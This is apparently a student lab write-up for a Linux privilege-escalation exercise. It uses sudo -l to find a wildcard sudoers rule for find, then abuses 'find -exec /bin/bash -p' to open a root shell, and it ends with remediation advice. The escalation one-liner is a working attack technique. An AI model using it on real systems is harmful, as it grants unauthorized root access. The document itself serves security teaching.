## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Week-7-%E2%80%90-Linux-Privilege-Escalation)

# Discovery
<img width="653" height="180" alt="image" src="https://github.com/user-attachments/assets/c1a7fa82-12f8-4862-bd81-e2b9dfa238ee" />

* Run the following command to list your sudo rights:
```
sudo -l
```

<img width="1026" height="178" alt="image" src="https://github.com/user-attachments/assets/27851f18-d4ce-47b5-9d45-6aa7e4537fb2" />

***

| Command | Output |
| - | - |
| `sudo -l` |  lists what you may run with sudo; it never executes anything. |

* The output line matches the policy above. The alarm bell is *: it matches any arguments at all - including -exec /bin/bash -p \;.

# Exploitation
<img width="647" height="199" alt="image" src="https://github.com/user-attachments/assets/e96ff21a-8e73-4724-88f1-45adc50521c1" />

## Step 1: Abuse find -exec to start a root shell.
```
sudo find /opt/lab/tools/ -exec /bin/bash -p \;
id    # uid=0(root)
uid=0(root) gid=0(root) groups=0(root)
```
*** 
<img width="596" height="141" alt="image" src="https://github.com/user-attachments/assets/14953bc0-e786-4e22-a7a7-bf7b4359b11c" />

***

| Command | Output |
| - | - |
| `sudo find ...` |  runs find as root, which the rule allows (the path and the * after it match). |
| `-exec /bin/bash -p \;` |  for each item found, run the command given. That command is /bin/bash -p - a root shell that keeps its privileged euid (see V1). |
| `\;` | tells -exec where the command ends. The semicolon must be escaped with a backslash (\;) so your shell does not treat it as its own command separator before find ever sees it. |
* No timer involved: 
   * Sudo grants root immediately, so the shell is root the moment it opens.

# Proof
* Inside the new shell, id prints uid=0(root). That single line is the proof; capture it with id > /tmp/pwned_2 if you need a file instead.

<img width="650" height="229" alt="image" src="https://github.com/user-attachments/assets/c4af0b28-864d-4811-b31a-784c541396f9" />

# Remediation
* No wildcards in sudoers command lists. Allow exact binaries with fixed arguments, or a reviewed wrapper script that runs the one thing users need. And teach the habit: sudo -l is step one of any enumeration.
